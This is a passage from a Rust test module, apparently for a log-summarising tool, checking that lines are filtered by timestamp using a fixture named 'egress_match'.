    #[test]
    fn since_filters_by_timestamp() {
        let old =
            golden("egress_match").replace("2026-11-24T12:00:00.123Z", "2026-11-20T12:00:00.000Z");
        let s = summarise(&[old, golden("egress_match")]);
        assert_eq!(s.lines, 1);
        assert_eq!(s.first.as_deref(), Some("2026-11-24T12:00:00.123Z"));
        assert_eq!(s.last.as_deref(), Some("2026-11-24T12:00:00.123Z"));
    }
}
